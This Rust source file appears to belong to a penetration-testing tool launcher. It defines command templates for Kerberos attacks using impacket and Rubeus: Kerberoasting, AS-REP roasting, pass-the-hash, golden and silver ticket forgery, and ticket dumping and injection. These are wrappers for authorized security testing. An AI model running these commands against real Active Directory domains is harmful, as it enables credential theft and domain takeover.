use crate::tools::types::{Category, InputKind, Mode, OutputFormat, Tool};

pub const KERBEROS_CAT: Category = Category {
    name: "Kerberos Attacks",
    tools: &[GETUSERSPNS, GETNPUSERS, TICKETER, RUBEUS, KINIT, KVNO],
};

const GETUSERSPNS: Tool = Tool {
    name: "GetUserSPNs",
    binary: "impacket-GetUserSPNs",
    modes: &[
        Mode {
            name: "Kerberoast (Auth)",
            cmd_template: "impacket-GetUserSPNs -request -dc-ip {dc_ip} \"{domain}/{username}:{password}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Domain, InputKind::Username, InputKind::Password],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Kerberoast (Pass-The-Hash)",
            cmd_template: "impacket-GetUserSPNs -request -dc-ip {dc_ip} -hashes {hash} \"{domain}/{username}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Hash, InputKind::Domain, InputKind::Username],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "List SPNs (No Request)",
            cmd_template: "impacket-GetUserSPNs -dc-ip {dc_ip} \"{domain}/{username}:{password}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Domain, InputKind::Username, InputKind::Password],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Kerberoast Format (Hashcat)",
            cmd_template: "impacket-GetUserSPNs -request -dc-ip {dc_ip} -outputfile {output_file} \"{domain}/{username}:{password}\"",
            inputs: &[InputKind::DomainControllerIp, InputKind::Domain, InputKind::Username, InputKind::Password],
            output_format: OutputFormat::Raw,
            file_ext: "hash",
        },
    ],
};

const GETNPUSERS: Tool = Tool {
    name: "GetNPUsers",
    binary: "impacket-GetNPUsers",
    modes: &[
        Mode {
            name: "AS-REP Roast (Auth)",
            cmd_template: "impacket-GetNPUsers -request -dc-ip {dc_ip} \"{domain}/{username}:{password}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Domain, InputKind::Username, InputKind::Password],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "AS-REP Roast (Pass-The-Hash)",
            cmd_template: "impacket-GetNPUsers -request -dc-ip {dc_ip} -hashes {hash} \"{domain}/{username}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Hash, InputKind::Domain, InputKind::Username],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "AS-REP Roast (Wordlist)",
            cmd_template: "impacket-GetNPUsers -request -dc-ip {dc_ip} -usersfile {wordlist} -format hashcat {domain}/ > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Wordlist, InputKind::Domain],
            output_format: OutputFormat::Raw,
            file_ext: "hash",
        },
        Mode {
            name: "List DONT_REQ_PREAUTH Users",
            cmd_template: "impacket-GetNPUsers -dc-ip {dc_ip} \"{domain}/{username}:{password}\" > {output_file}",
            inputs: &[InputKind::DomainControllerIp, InputKind::Domain, InputKind::Username, InputKind::Password],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
    ],
};

const TICKETER: Tool = Tool {
    name: "ticketer",
    binary: "impacket-ticketer",
    modes: &[
        Mode {
            name: "Create Golden Ticket",
            cmd_template: "impacket-ticketer -nthash {hash} -domain-sid {value} -domain {domain} {username} > {output_file} && mv *.ccache {output_file}",
            inputs: &[InputKind::Hash, InputKind::FreeText, InputKind::Domain, InputKind::Username],
            output_format: OutputFormat::Raw,
            file_ext: "ccache",
        },
        Mode {
            name: "Create Silver Ticket",
            cmd_template: "impacket-ticketer -nthash {hash} -domain-sid {value} -domain {domain} -spn {spn} {username} > {output_file} && mv *.ccache {output_file}",
            inputs: &[InputKind::Hash, InputKind::FreeText, InputKind::Domain, InputKind::Spn, InputKind::Username],
            output_format: OutputFormat::Raw,
            file_ext: "ccache",
        },
        Mode {
            name: "Create Ticket (AES Key)",
            cmd_template: "impacket-ticketer -aesKey {hash} -domain-sid {value} -domain {domain} {username} > {output_file} && mv *.ccache {output_file}",
            inputs: &[InputKind::Hash, InputKind::FreeText, InputKind::Domain, InputKind::Username],
            output_format: OutputFormat::Raw,
            file_ext: "ccache",
        },
        Mode {
            name: "Create Ticket (Extra SIDs)",
            cmd_template: "impacket-ticketer -nthash {hash} -domain-sid {value} -extra-sid {target} -domain {domain} {username} > {output_file} && mv *.ccache {output_file}",
            inputs: &[InputKind::Hash, InputKind::FreeText, InputKind::Target, InputKind::Domain, InputKind::Username],
            output_format: OutputFormat::Raw,
            file_ext: "ccache",
        },
    ],
};

const RUBEUS: Tool = Tool {
    name: "Rubeus",
    binary: "Rubeus.exe", // Note: Usually run via wine or mono on Linux, or drop onto target. Assuming wine or alias.
    modes: &[
        Mode {
            name: "AS-REP Roast (All)",
            cmd_template: "Rubeus.exe asreproast /format:hashcat /outfile:{output_file}",
            inputs: &[],
            output_format: OutputFormat::Raw,
            file_ext: "txt",
        },
        Mode {
            name: "Kerberoast (All)",
            cmd_template: "Rubeus.exe kerberoast /format:hashcat /outfile:{output_file}",
            inputs: &[],
            output_format: OutputFormat::Raw,
            file_ext: "txt",
        },
        Mode {
            name: "Dump Tickets (Triage)",
            cmd_template: "Rubeus.exe triage > {output_file}",
            inputs: &[],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Pass The Ticket (PTT)",
            cmd_template: "Rubeus.exe ptt /ticket:{file} > {output_file}",
            inputs: &[InputKind::File],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
    ],
};

const KINIT: Tool = Tool {
    name: "kinit",
    binary: "kinit",
    modes: &[
        Mode {
            name: "Request TGT (Password)",
            cmd_template: "echo \"{password}\" | kinit {username}@{domain} > {output_file} 2>&1",
            inputs: &[InputKind::Password, InputKind::Username, InputKind::Domain],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Request TGT (Keytab)",
            cmd_template: "kinit -k -t {file} {username}@{domain} > {output_file} 2>&1",
            inputs: &[InputKind::File, InputKind::Username, InputKind::Domain],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "List Cache",
            cmd_template: "klist > {output_file}",
            inputs: &[],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Destroy Cache",
            cmd_template: "kdestroy > {output_file} 2>&1",
            inputs: &[],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
    ],
};

const KVNO: Tool = Tool {
    name: "kvno",
    binary: "kvno",
    modes: &[
        Mode {
            name: "Request SPN Ticket",
            cmd_template: "kvno {spn} > {output_file}",
            inputs: &[InputKind::Spn],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Request Multiple SPNs",
            cmd_template: "kvno -f {file} > {output_file}",
            inputs: &[InputKind::File],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Request U2U Ticket",
            cmd_template: "kvno -U {username} {spn} > {output_file}",
            inputs: &[InputKind::Username, InputKind::Spn],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
        Mode {
            name: "Enterprise Principal Name",
            cmd_template: "kvno --enterprise {username}@{domain} > {output_file}",
            inputs: &[InputKind::Username, InputKind::Domain],
            output_format: OutputFormat::Lines,
            file_ext: "txt",
        },
    ],
};
